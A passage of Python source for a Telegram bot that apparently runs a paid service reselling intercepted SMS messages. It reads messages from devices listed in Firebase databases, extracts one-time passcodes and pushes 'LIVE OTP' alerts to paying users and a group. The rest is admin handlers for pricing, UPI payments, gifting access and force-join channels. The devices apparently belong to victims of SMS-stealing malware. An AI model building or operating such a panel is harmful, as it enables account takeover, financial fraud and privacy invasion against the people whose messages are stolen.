                    "⚡ 𝗟𝗜𝗩𝗘 𝗢𝗧𝗣 𝗥𝗘𝗖𝗘𝗜𝗩𝗘𝗗",
                    "",
                    f"📱 𝗡𝘂𝗺𝗯𝗲𝗿 » {phone_label}",
                    f"👤 𝗙𝗿𝗼𝗺 » {sender}",
                    f"🕒 𝗧𝗶𝗺𝗲 » {when} • 🌐 {fb_tag}",
                    "",
                    f"{body}",
                    "",
                    f"🔑 𝗢𝗧𝗣 𝗖𝗢𝗗𝗘 » {otp}",
                    "⚡",
                ]
                formatted_alert = _bold_blockquote("\n".join(alert_lines))
                try:
                    sent_message = await bot.send_message(chat_id=chat_id, text=formatted_alert, parse_mode="HTML")
                    seen_fingerprints.add(fp)
                    state = sms_monitor_state.get(uid)
                    if state is not None and state is current_state:
                        state.setdefault("sent_message_ids", []).append(sent_message.message_id)
                except Exception as e:
                    logger.error("[SMS MONITOR] user notify error uid=%s err=%r", uid, e)
                if otp_group_id:
                    try:
                        await bot.send_message(chat_id=otp_group_id, text=formatted_alert, parse_mode="HTML")
                    except Exception as e:
                        logger.error("[OTP GROUP] forward error group=%s err=%r", otp_group_id, e)
            if len(seen_fingerprints) > 500:
                seen_fingerprints = set(fp for _, _, fp in current_fps)
            await asyncio.sleep(SMS_MONITOR_INTERVAL)

        if stop_reason == "idle":
            await _delete_monitor_messages(bot, uid, chat_id)
            try:
                await bot.send_message(
                    chat_id=chat_id,
                    text=_bold_blockquote("⏱️ 𝗠𝗢𝗡𝗜𝗧𝗢𝗥 𝗔𝗨𝗧𝗢-𝗦𝗧𝗢𝗣𝗣𝗘𝗗\n\n⚠️ 𝟭𝟬 𝗺𝗶𝗻𝘂𝘁𝗲𝘀 𝘀𝗲 𝗸𝗼𝗶 𝗯𝘂𝘁𝘁𝗼𝗻 𝗻𝗮𝗵𝗶 𝗱𝗮𝗯𝗮𝘆𝗮\n\n🔄 𝗔𝗰𝗰𝗲𝘀𝘀 𝗮𝗴𝗮𝗶𝗻 𝗸𝗲 𝗹𝗶𝘆𝗲 /start 𝗱𝗮𝗯𝗮𝗼."),
                    parse_mode="HTML", reply_markup=connect_inline_kb(uid),
                )
            except Exception:
                pass
        elif stop_reason == "revoked":
            await _delete_monitor_messages(bot, uid, chat_id)
            try:
                await bot.send_message(
                    chat_id=chat_id,
                    text=_bold_blockquote("⛔ 𝗠𝗢𝗡𝗜𝗧𝗢𝗥 𝗦𝗧𝗢𝗣𝗣𝗘𝗗\n\n⚠️ 𝗬𝗼𝘂𝗿 𝗮𝗰𝗰𝗲𝘀𝘀 𝗵𝗮𝘀 𝗯𝗲𝗲𝗻 𝗿𝗲𝘃𝗼𝗸𝗲𝗱.\n\n🔗 𝗥𝗲𝗷𝗼𝗶𝗻 𝗮𝗹𝗹 𝗰𝗵𝗮𝗻𝗻𝗲𝗹𝘀 𝗮𝗻𝗱 𝘀𝗲𝗻𝗱 /start"),
                    parse_mode="HTML", reply_markup=connect_inline_kb(uid),
                )
            except Exception:
                pass
    except asyncio.CancelledError:
        raise
    except Exception as e:
        logger.error("[SMS MONITOR] crashed uid=%s err=%r", uid, e)
    finally:
        try:
            await session.close()
        except Exception:
            pass
        current_state = sms_monitor_state.get(uid)
        if current_state is state:
            sms_monitor_state.pop(uid, None)
            sms_monitor_tasks.pop(uid, None)


def start_sms_monitor(bot, uid: int, chat_id: int, device_id: str, unlimited: bool = False, baseline_fingerprints=None, fb_url: str = "", phone: str = "", fb_tag: str = ""):
    stop_sms_monitor(uid)
    task_token = object()
    state = {
        "device_id": device_id, "chat_id": chat_id, "sent_message_ids": [], "bot": bot,
        "unlimited": unlimited, "baseline_fingerprints": set(baseline_fingerprints or ()),
        "fb_url": fb_url, "phone": phone, "fb_tag": fb_tag,
        "task_token": task_token, "last_activity": time.monotonic(),
    }
    sms_monitor_state[uid] = state
    sms_monitor_tasks[uid] = asyncio.create_task(_sms_monitor_loop(
        bot, uid, chat_id, device_id, unlimited=unlimited,
        baseline_fingerprints=baseline_fingerprints, fb_url=fb_url,
        task_token=task_token, state=state,
    ))


def _parse_prefixed(device_id: str):
    if "|" in device_id:
        parts = device_id.split("|", 1)
        return parts[0], parts[1]
    return "", device_id


def _find_fb_url_by_tag(uid: int, tag: str) -> Optional[str]:
    for url, t in global_fb_list:
        if t == tag:
            return url
    sess = user_sessions.get(uid)
    if sess:
        for url, t in sess.get("fb_list", []):
            if t == tag:
                return url
    return None


# ============================================================
# ADMIN CALLBACKS
# ============================================================
def _admin_only(uid: int) -> bool:
    return uid in ADMIN_IDS


async def _admin_show_firebases(q):
    text = _build_admin_fb_text()
    await q.edit_message_text(text, parse_mode="HTML", reply_markup=admin_firebases_kb())
    await _start_admin_panel_live_task(q.bot, q.from_user.id, q.message.chat_id, q.message.message_id)


async def admin_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    global global_fb_list, maintenance_mode, _last_refresh_time
    q = update.callback_query
    uid = q.from_user.id
    if not _admin_only(uid):
        await q.answer("Admin only.", show_alert=True)
        return
    await q.answer()
    data = q.data
    if not (data == "admin_manage_fb" or data.startswith("admin_fb_refresh:") or data.startswith("admin_fb_info:") or data.startswith("admin_fb_delete:")):
        _stop_admin_panel_live_task(uid)

    if data == "admin_panel":
        await q.edit_message_text("👑 <b>ADMIN PANEL</b>\n\nSelect an action:", parse_mode="HTML", reply_markup=admin_panel_kb())
        return
    if data == "admin_users":
        await q.edit_message_text(f"👥 <b>USERS</b>\n\n📊 Total Users: <code>{len(known_users)}</code>\n💾 Active Sessions: <code>{len(user_sessions)}</code>\n📨 Active Monitors: <code>{len(sms_monitor_tasks)}</code>", parse_mode="HTML", reply_markup=admin_back_kb())
        return
    if data == "admin_pricing":
        await q.edit_message_text(_build_pricing_text(), parse_mode="HTML", reply_markup=admin_pricing_kb())
        return
    if data == "admin_add_plan":
        context.user_data["admin_action"] = "add_plan"
        await q.edit_message_text("➕ <b>ADD PLAN</b>\n\nFormat bhejein: <code>&lt;hours&gt; &lt;price&gt;</code>\nExample: <code>24 20</code> (24 hours = ₹20)", parse_mode="HTML", reply_markup=admin_back_kb())
        return
    if data.startswith("admin_del_plan:"):
        try:
            idx = int(data.split(":", 1)[1])
            plans = _get_pricing_plans()
            if 0 <= idx < len(plans):
                plans.pop(idx)
                bot_settings["pricing_plans"] = plans
                _save_bot_settings()
            await q.edit_message_text(_build_pricing_text(), parse_mode="HTML", reply_markup=admin_pricing_kb())
        except Exception:
            pass
        return
    if data == "admin_set_upi":
        context.user_data["admin_action"] = "admin_set_upi"
        await q.edit_message_text("💳 <b>SET UPI</b>\n\nUPI ID bhejein (e.g. <code>name@upi</code>).", parse_mode="HTML", reply_markup=admin_back_kb())
        return
    if data == "admin_set_qr":
        context.user_data["admin_action"] = "admin_set_qr"
        await q.edit_message_text("📸 <b>SET QR</b>\n\nQR code ki photo bhejein.", parse_mode="HTML", reply_markup=admin_back_kb())
        return
    if data == "admin_otp_group":
        current = otp_group_id or "Not Set"
        context.user_data["admin_action"] = "set_otp_group"
        await q.edit_message_text(f"📢 <b>OTP GROUP SETTINGS</b>\n\nCurrent Group: <code>{_esc(current)}</code>\n\nGroup ID bhejein (e.g. <code>-1001234567890</code>).\n⚠️ Bot ko group me admin hona chahiye.", parse_mode="HTML", reply_markup=admin_back_kb())
        return
    if data == "admin_gift_access":
        await q.edit_message_text("🎁 <b>Gift Access</b>\n\nSingle ya All users ko hours do.", parse_mode="HTML", reply_markup=admin_gift_kb())
        return
    if data == "admin_gift_single":
        context.user_data["admin_action"] = "gift_single"
        await q.edit_message_text("👤 <b>Gift Single User</b>\n\nFormat: <code>&lt;user_id&gt; &lt;hours&gt;</code>\nExample: <code>123456789 5</code>", parse_mode="HTML", reply_markup=admin_gift_kb())
        return
    if data == "admin_gift_all":
        context.user_data["admin_action"] = "gift_all"
        await q.edit_message_text(f"👥 <b>Gift All Users</b>\n\nSirf hours bhejein. Total users: <code>{len(known_users)}</code>", parse_mode="HTML", reply_markup=admin_gift_kb())
        return
    if data == "admin_toggle_maintenance":
        maintenance_mode = not maintenance_mode
        _save_maintenance_mode()
        notice = _bold_blockquote("🛠️ 𝗠𝗔𝗜𝗡𝗧𝗘𝗡𝗔𝗡𝗖𝗘 𝗠𝗢𝗗𝗘 𝗢𝗡 ⚙️") if maintenance_mode else _bold_blockquote("✅ 𝗕𝗢𝗧 𝗠𝗔𝗜𝗡𝗧𝗘𝗡𝗔𝗡𝗖𝗘 𝗠𝗢𝗗𝗘 𝗢𝗙𝗙")
        sent = failed = 0
        for target_uid in list(known_users):
            try:
                await context.bot.send_message(chat_id=target_uid, text=notice, parse_mode="HTML")
                sent += 1
            except Exception:
                failed += 1
        await q.edit_message_text(f"{notice}\n\n📨 Sent: {sent}\n❌ Failed: {failed}", parse_mode="HTML", reply_markup=admin_panel_kb())
        return
    if data == "admin_back":
        context.user_data.pop("admin_action", None)
        await q.edit_message_text("👑 <b>ADMIN PANEL</b>\n\nSelect an action:", parse_mode="HTML", reply_markup=admin_panel_kb())
        return
    if data == "admin_stats":
        online_total = len(_dedupe_devices(global_device_cache.get("devices") or {}))
        offline_total = int(global_device_cache.get("offline_count", 0) or 0)
        await q.edit_message_text(
            f"📊 <b>{BRAND_NAME} — Bot Statistics</b>\n\n"
            f"👥 Total users: <code>{len(known_users)}</code>\n"
            f"🔗 Firebases: <code>{len(global_fb_list)}</code>\n"
            f"🔗 Force-join channels: <code>{len(REQUIRED_CHANNELS)}</code>\n"
            f"🟢 Valid Online numbers: <code>{online_total}</code>\n"
            f"🔴 Offline devices: <code>{offline_total}</code>\n"
            f"📨 Active SMS monitors: <code>{len(sms_monitor_tasks)}</code>\n"
            f"📢 OTP Group: <code>{_esc(otp_group_id or 'Not Set')}</code>\n"
            f"🐘 Neon DB: <code>{'Connected ✅' if db_pool else 'Not Connected ❌'}</code>",
            parse_mode="HTML", reply_markup=admin_back_kb()
        )
        return
    if data == "admin_add_firebase":
        if len(global_fb_list) >= MAX_FIREBASES:
            await q.answer(f"Max {MAX_FIREBASES} Firebase allowed.", show_alert=True)
            return
        context.user_data["admin_action"] = "add_firebase"
        await q.edit_message_text("➕ <b>Add Firebase</b>\n\nFirebase Realtime Database URL bhejein.\nExample: <code>https://xxx-default-rtdb.firebaseio.com</code>", parse_mode="HTML", reply_markup=admin_back_kb())
        return
    if data == "admin_manage_fb":
        await _admin_show_firebases(q)
        return
    if data.startswith("admin_fb_refresh:"):
        try:
            idx = int(data.split(":", 1)[1])
            if idx < 0 or idx >= len(global_fb_list):
                await q.answer("Invalid Firebase.", show_alert=True)
                return
            url, tag = global_fb_list[idx]
            await q.edit_message_text(f"⏳ Refreshing <code>{_esc(tag)}</code>...", parse_mode="HTML")
            await refresh_global_device_cache()
            _last_refresh_time = time.monotonic()
            await q.edit_message_text(_build_admin_fb_text(), parse_mode="HTML", reply_markup=admin_firebases_kb())
            await _start_admin_panel_live_task(context.bot, uid, q.message.chat_id, q.message.message_id)
        except Exception as e:
            logger.error("admin_fb_refresh: %s", e)
        return
    if data.startswith("admin_fb_delete:"):
        try:
            idx = int(data.split(":", 1)[1])
            if idx < 0 or idx >= len(global_fb_list):
                await q.answer("Invalid Firebase.", show_alert=True)
                return
            removed = global_fb_list.pop(idx)
            _retag_global_firebases()
            _save_global_firebases()
            await q.edit_message_text(f"🗑 <b>Deleted</b>\n\nRemoved: <code>{_esc(removed[1])}</code>\nRemaining: {len(global_fb_list)}/{MAX_FIREBASES}", parse_mode="HTML", reply_markup=admin_firebases_kb())
        except Exception as e:
            logger.error("admin_fb_delete: %s", e)
        return
    if data.startswith("admin_fb_info:"):
        try:
            idx = int(data.split(":", 1)[1])
            if idx < 0 or idx >= len(global_fb_list):
                await q.answer("Invalid Firebase.", show_alert=True)
                return
            url, tag = global_fb_list[idx]
            per_fb = global_device_cache.get("per_fb", {}) or {}
            counts = per_fb.get(tag) or {}
            online = int(counts.get("online", 0))
            offline = int(counts.get("offline", 0))
            await q.edit_message_text(
                f"📋 <b>{_esc(tag)}</b>\n\n🟢 Online: <code>{online}</code>\n🔴 Offline: <code>{offline}</code>\n📊 Total: <code>{online + offline}</code>\n🕒 <code>{_esc(global_device_cache.get('updated_at', ''))}</code>",
                parse_mode="HTML", reply_markup=admin_firebases_kb()
            )
        except Exception as e:
            logger.error("admin_fb_info: %s", e)
        return
    if data == "admin_channels":
        if REQUIRED_CHANNELS:
            lines = ["📋 <b>Force-Join Channels</b>\n"]
            for i, channel in enumerate(REQUIRED_CHANNELS, 1):
                lines.append(f"{i}. <code>{_esc(channel.get('label', channel.get('id')))}</code>")
            text = "\n".join(lines)
        else:
            text = "📋 <b>Force-Join Channels</b>\n\nNo channels configured."
        await q.edit_message_text(text, parse_mode="HTML", reply_markup=admin_channels_kb())
        return
    if data == "admin_add_channel":
        context.user_data["admin_action"] = "add_channel"
        await q.edit_message_text("➕ <b>Add Force-Join Channel</b>\n\nChannel username bhejein, example: <code>@mychannel</code>", parse_mode="HTML", reply_markup=admin_back_kb())
        return
    if data == "admin_broadcast":
        context.user_data["admin_action"] = "broadcast"
        await q.edit_message_text("📢 <b>Broadcast</b>\n\nBroadcast message bhejein.", parse_mode="HTML", reply_markup=admin_back_kb())
        return
    if data.startswith("admin_remove_channel:"):
        try:
            index = int(data.split(":", 1)[1])
            removed = REQUIRED_CHANNELS.pop(index)
            _save_required_channels()
            await q.edit_message_text(f"✅ Removed: <code>{_esc(removed.get('label', removed.get('id')))}</code>", parse_mode="HTML", reply_markup=admin_channels_kb())
        except (ValueError, IndexError):
            await q.answer("Invalid channel.", show_alert=True)
        return


# ============================================================
# SMS VIEW
# ============================================================
async def _show_sms_safe(q, info: dict, device_id: str, updated_at: Optional[str] = None):
    fb_url = info.get("fb_url", "")
    real_cid = info.get("real_cid", device_id)
    tag = info.get("fb_tag", "?")
    if not fb_url:
        parsed_tag, parsed_cid = _parse_prefixed(device_id)
        fb_url = _find_fb_url_by_tag(q.from_user.id, parsed_tag)
        if not fb_url:
            await _safe_edit_callback_message(q, "❌ <b>Device info missing.</b>", parse_mode="HTML", reply_markup=connect_inline_kb(q.from_user.id))
            return
        real_cid = parsed_cid
        tag = parsed_tag
    pairs = await fetch_last_sms(fb_url, real_cid, limit=FB_MESSAGES_LIMIT)
    if not pairs:
        await _safe_edit_callback_message(q, f"📭 <b>No SMS records found.</b>\n\n🌐 Firebase: <code>{_esc(tag)}</code>\n📱 Device: <code>{_esc(real_cid)}</code>", parse_mode="HTML", reply_markup=sms_view_kb(device_id))
        return
    lines = [
        f"📩 <b>LAST {len(pairs)} SMS</b>", "",
        "━━━━━━━━━━━━━━━━━━━━━━━",
        f"🌐 Firebase: <code>{_esc(tag)}</code>",
        f"📱 Device: <code>{_esc(real_cid)}</code>",
        "━━━━━━━━━━━━━━━━━━━━━━━",
    ]
    circled_numbers = ("①", "②", "③", "④", "⑤")
    for i, (ts_key, m) in enumerate(pairs, 1):
        sender = _extract_msg_sender(m)
        body = _extract_msg_body(m)
        when = _extract_msg_time(m, ts_key)
        otp = _extract_otp(body)
        if not body:
            body = "(no message body)"
        num_mark = circled_numbers[i - 1] if i <= 5 else f"{i}."
        lines.append("")
        lines.append(f"{num_mark} {_esc(sender)}")
        lines.append(f"🕒 {_esc(when)}")
        lines.append("")
        lines.append(_esc(body))
        if otp:
            lines.append("")
            lines.append(f"🔑 OTP: <code>{_esc(otp)}</code>")
    lines.append("")
    lines.append("━━━━━━━━━━━━━━━━━━━━━━━")
    await _safe_edit_callback_message(q, "\n".join(lines), parse_mode="HTML", reply_markup=sms_view_kb(device_id))


# ============================================================
# USER CALLBACKS
# ============================================================
async def device_list_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    await q.answer()
    if not await _require_access(update, context, edit_target=q.message):
        return
    uid = q.from_user.id
    sess = await _ensure_session(uid)
    touch_sms_monitor(uid)
    if not sess.get("devices"):
        await get_number_callback(update, context)
        return
    await _show_cached_device_list(q, sess)


async def device_page_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    await q.answer()
    if not await _require_access(update, context, edit_target=q.message):
        return
    uid = q.from_user.id
    sess = await _ensure_session(uid)
    touch_sms_monitor(uid)
    try:
        page = int(q.data.split(":", 1)[1])
    except Exception:
        page = 0
    sess["device_page"] = page
    await _show_cached_device_list(q, sess)


async def device_view_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    await q.answer()
    if not await _require_access(update, context, edit_target=q.message):
        return
    uid = q.from_user.id
    sess = await _ensure_session(uid)
    touch_sms_monitor(uid)
    device_id = q.data.split(":", 1)[1]
    await _show_device_view(q, context, sess, device_id)


async def sms_view_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    await q.answer()
    if not await _require_access(update, context, edit_target=q.message):
        return
    uid = q.from_user.id
    sess = await _ensure_session(uid)
    touch_sms_monitor(uid)
    device_id = q.data.split(":", 1)[1]
    info = sess.get("devices", {}).get(device_id) or {}
    if not info:
        parsed_tag, parsed_cid = _parse_prefixed(device_id)
        fb_url = _find_fb_url_by_tag(uid, parsed_tag)
        if fb_url:
            info = {"fb_url": fb_url, "fb_tag": parsed_tag, "real_cid": parsed_cid, "phone": "", "online": True, "raw": {}}
            sess.setdefault("devices", {})[device_id] = info
        else:
            await _safe_edit_callback_message(q, "❌ <b>Device not found.</b>", parse_mode="HTML", reply_markup=connect_inline_kb(uid))
            return
    await _show_sms_safe(q, info, device_id)


async def sms_refresh_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await sms_view_callback(update, context)


async def menu_back_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    await q.answer()
    uid = q.from_user.id
    touch_sms_monitor(uid)
    _stop_admin_panel_live_task(uid)
    text = _bold_blockquote(build_welcome_caption_joined(q.from_user.first_name or "User", uid))
    await _safe_edit_callback_message(q, text, parse_mode="HTML", reply_markup=connect_inline_kb(uid))


# ============================================================
# LOOPS & POST INIT
# ============================================================
async def _maintenance_loop(bot):
    while True:
        try:
            await asyncio.sleep(ACCESS_CHECK_INTERVAL)
            gc.collect()
            for uid, task in list(sms_monitor_tasks.items()):
                if task.done():
                    sms_monitor_tasks.pop(uid, None)
            for uid in list(sms_monitor_state.keys()):
                if uid in ADMIN_IDS:
                    continue
                if not has_access(uid):
                    stop_sms_monitor(uid)
        except asyncio.CancelledError:
            raise
        except Exception as exc:
            logger.error("maintenance loop: %s", exc)


async def _post_init(app):
    global BOT_USERNAME
    await _db_init_and_load()
    try:
        me = await app.bot.get_me()
        if me.username:
            BOT_USERNAME = me.username
    except Exception:
        pass
    logger.info("%s started. Username: @%s", BRAND_NAME, BOT_USERNAME)
    asyncio.create_task(_maintenance_loop(app.bot))
    asyncio.create_task(_global_device_refresh_loop())


async def _post_stop(app):
    for task in list(sms_monitor_tasks.values()):
        if not task.done():
            task.cancel()
    if sms_monitor_tasks:
        await asyncio.gather(*sms_monitor_tasks.values(), return_exceptions=True)
    sms_monitor_tasks.clear()
    sms_monitor_state.clear()
    if db_write_queue is not None:
        try:
            await asyncio.wait_for(db_write_queue.join(), timeout=5)
        except Exception:
            pass
    if db_writer_task and not db_writer_task.done():
        db_writer_task.cancel()
    if db_pool is not None:
        try:
            await db_pool.close()
        except Exception:
            pass
    logger.info("Shutdown complete.")


async def _error_handler(update: object, context: ContextTypes.DEFAULT_TYPE):
    logger.error("Handler error: %s", context.error)


# ============================================================
# CALLBACK ROUTER
# ============================================================
async def callback_router(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    data = q.data or ""
    logger.info("[CALLBACK] data=%s uid=%s", data, q.from_user.id)
    if data == "force_verify":
        await force_verify_callback(update, context)
        return
    if data == "noop":
        await q.answer()
        return
    if data.startswith("pay_approve:"):
        await pay_approve_callback(update, context)
        return
    if data.startswith("pay_reject:"):
        await pay_reject_callback(update, context)
        return
    if data.startswith("buy_plan:"):
        await buy_plan_callback(update, context)
        return
    if data.startswith("admin_"):
        await admin_callback(update, context)
        return
    if data in ("generate_number", "get_number", "scan_active"):
        await get_number_callback(update, context)
        return
    if data == "device_list":
        await device_list_callback(update, context)
        return
    if data.startswith("devpage:"):
        await device_page_callback(update, context)
        return
    if data.startswith("dev:"):
        await device_view_callback(update, context)
        return
    if data.startswith("sms:"):
        await sms_view_callback(update, context)
        return
    if data.startswith("sms_refresh:"):
        await sms_refresh_callback(update, context)
        return
    if data.startswith("copynum:"):
        await copy_num_callback(update, context)
        return
    if data == "refer_earn":
        await refer_earn_callback(update, context)
        return
    if data == "buy_access":
        await buy_access_callback(update, context)
        return
    if data == "profile":
        await profile_callback(update, context)
        return
    if data == "menu_back":
        await menu_back_callback(update, context)
        return


# ============================================================
# MAIN
# ============================================================
def main():
    app = (
        Application.builder()
        .token(BOT_TOKEN)
        .post_init(_post_init)
        .post_stop(_post_stop)
        .build()
    )
    app.add_handler(CommandHandler("start", start_cmd))
    app.add_handler(CommandHandler("admin", admin_cmd))
    app.add_handler(CallbackQueryHandler(callback_router))
    app.add_handler(MessageHandler(filters.PHOTO, photo_router))
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, text_router))
    app.add_error_handler(_error_handler)
    logger.info("Starting %s polling...", BRAND_NAME)
    app.run_polling(allowed_updates=Update.ALL_TYPES, drop_pending_updates=True)


if __name__ == "__main__":
    main()
